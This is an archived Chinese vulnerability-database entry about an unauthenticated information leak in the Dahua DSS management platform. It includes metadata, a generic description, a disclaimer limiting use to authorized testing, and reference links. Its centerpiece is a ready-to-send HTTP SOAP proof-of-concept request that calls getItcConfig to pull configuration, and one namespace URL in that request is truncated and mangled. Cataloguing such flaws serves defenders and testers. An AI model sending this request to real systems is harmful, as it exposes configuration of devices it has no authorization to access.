---
title: 大华DSS综合管理平台 /itc/services/adminOperate 信息泄露漏洞
cve: ''
severity: 中危
type: 敏感信息泄露
vendor: 大华
product: 大华DSS
published: '2024-11-25'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/127d881f-e54b-4478-87ea-ef5adc1685c8
biupoc_url: https://poc.biu.life/ti/tIFUTjDSaxpX2tcIsh4do4SXLRlsNtup94RhFV9_Mg_N94tyL0UeDS2lk9kMDYpRphMkBKG1M2TVuIubLMdDxoz2ruSBxhKjEqP79kIJf9q5EKt710htFEutnxr3S1YPOnahIg
references:
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/bmth666/bmth_notes/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90(%E5%85%88%E7%9F%A5%E9%A6%96%E5%8F%91).md
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-47767
- https://stack.chaitin.com/vuldb/detail/43f1f59e-2c69-4e1f-83f0-62bbbc181350
- https://github.com/Nriver/wy876-POC/blob/main/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E7%B3%BB%E7%BB%9F%E5%B9%B3%E5%8F%B0%E7%AE%A1%E7%90%86%E5%AD%98%E5%9C%A8user_edit.action%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/MInggongK/dahuaExploitGUI
---

# 大华DSS综合管理平台 /itc/services/adminOperate 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tIFUTjDSaxpX2tcIsh4do4SXLRlsNtup94RhFV9_Mg_N94tyL0UeDS2lk9kMDYpRphMkBKG1M2TVuIubLMdDxoz2ruSBxhKjEqP79kIJf9q5EKt710htFEutnxr3S1YPOnahIg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：敏感信息泄露
- **影响产品**：大华DSS
- **收录日期**：2024-11-25
- **PoC 状态**：Public

## 描述

敏感信息泄露漏洞是指由于系统或应用程序的安全措施不足，导致敏感信息（如用户数据、系统配置、内部通信等）被未授权的第三方获取。这种漏洞可能由于不当的配置、缺乏访问控制、不安全的数据处理和传输等原因造成。攻击者可能利用泄露的信息进行进一步的攻击，如身份盗窃、欺诈、数据篡改等。

## PoC

```http
POST /itc/services/adminOperate HTTP/1.1
Host:
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Soapaction: 
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/62.0.3202.9 Safari/537.36

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/%22 xmlns:adm="http://adminoperateservice.webservice.dssc.dahua.c...">
<soapenv:Header/>
<soapenv:Body>
	<adm:getItcConfig/>
</soapenv:Body>
</soapenv:Envelope>
```

独立文件：[`pocs/2024/2024_大华dss综合管理平台-itc-services-adminoperate-信息泄露漏洞.http`](../../pocs/2024/2024_大华dss综合管理平台-itc-services-adminoperate-信息泄露漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/127d881f-e54b-4478-87ea-ef5adc1685c8
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://github.com/bmth666/bmth_notes/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90(%E5%85%88%E7%9F%A5%E9%A6%96%E5%8F%91).md
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-47767
- https://stack.chaitin.com/vuldb/detail/43f1f59e-2c69-4e1f-83f0-62bbbc181350
- https://github.com/Nriver/wy876-POC/blob/main/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E5%9F%8E%E5%B8%82%E5%AE%89%E9%98%B2%E7%9B%91%E6%8E%A7%E7%B3%BB%E7%BB%9F%E5%B9%B3%E5%8F%B0%E7%AE%A1%E7%90%86%E5%AD%98%E5%9C%A8user_edit.action%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/MInggongK/dahuaExploitGUI
